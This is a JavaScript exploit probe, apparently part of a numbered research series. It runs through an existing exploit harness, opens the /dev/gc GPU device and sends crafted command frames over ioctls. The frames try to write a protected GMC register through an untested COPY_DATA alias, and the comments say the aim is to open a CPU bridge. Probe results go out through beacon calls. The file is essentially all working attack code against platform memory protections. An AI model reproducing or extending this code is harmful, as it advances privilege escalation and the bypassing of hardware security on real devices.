// probe447 — GMC write via COPY_DATA register->register (untested alias).
// probe438 showed WRITE_DATA dst_sel=0 to 0x2840 is dropped, and probe326
// showed SET_CONFIG_REG to 0x2986 is dropped. But COPY_DATA reg->reg was never
// tested; probe291 proved the READ direction (0x2985->0x226e). If COPY_DATA
// can write 0x2985, the GMC aperture is programmable and the CPU bridge opens.
//
// Rounds: 0 open | 1 write 0x226e=0x1C00 | 2 COPY 0x226e->0x2985 (WR_CONFIRM) |
//         3 COPY 0x2985->0x226e | 4 READ 0x226e | 5 summary
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let w226e = -2, wCopy = -2, wRead = -2, val = 0, c1 = -2, c2 = -2, c3 = -2;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function regwriteframe(reg, value) {
  zero(F);
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00100000);
  write32(F + 0x0c, reg);
  write32(F + 0x10, 0x00000000);
  write32(F + 0x14, value);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
// probe326's proven COPY_DATA placement, with src/dst/ctrl parameterised.
function copyframe(ctrl, src, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, ctrl);
  write32(F + 0x10, src);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, dst);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { regwriteframe(0x226e, 0x1C00); return [FR('w226e'), RD('f1'), CL('cl1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) { copyframe(0x00100000, 0x226e, 0x2985); return [FR('cpw'), RD('f2'), CL('cl2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 3) { copyframe(0x00000000, 0x2985, 0x226e); return [FR('cpr'), RD('f3'), CL('cl3'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) return [RD('r4'), { address: t.errno_fn, args: [], tag: 'errno' }];
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); return false; }
  if (R === 1) { w226e = n(v[1]); c1 = n(v[3]); return false; }
  if (R === 2) { wCopy = n(v[1]); c2 = n(v[3]); return false; }
  if (R === 3) { wRead = n(v[1]); c3 = n(v[3]); return false; }
  if (R === 4) { val = Number((u64(ro) >> 8n) & 0xffffffffn); beacon('P447V', `val=0x${val.toString(16)}|w=${w226e},${wCopy},${wRead}|c=${c1},${c2},${c3}`); return false; }
  beacon('P447', `fd=${fd}|val=0x${val.toString(16)}|ok=${val === 0x1C00 ? 1 : 0}`);
  return false;
}
function poc_finish() {}
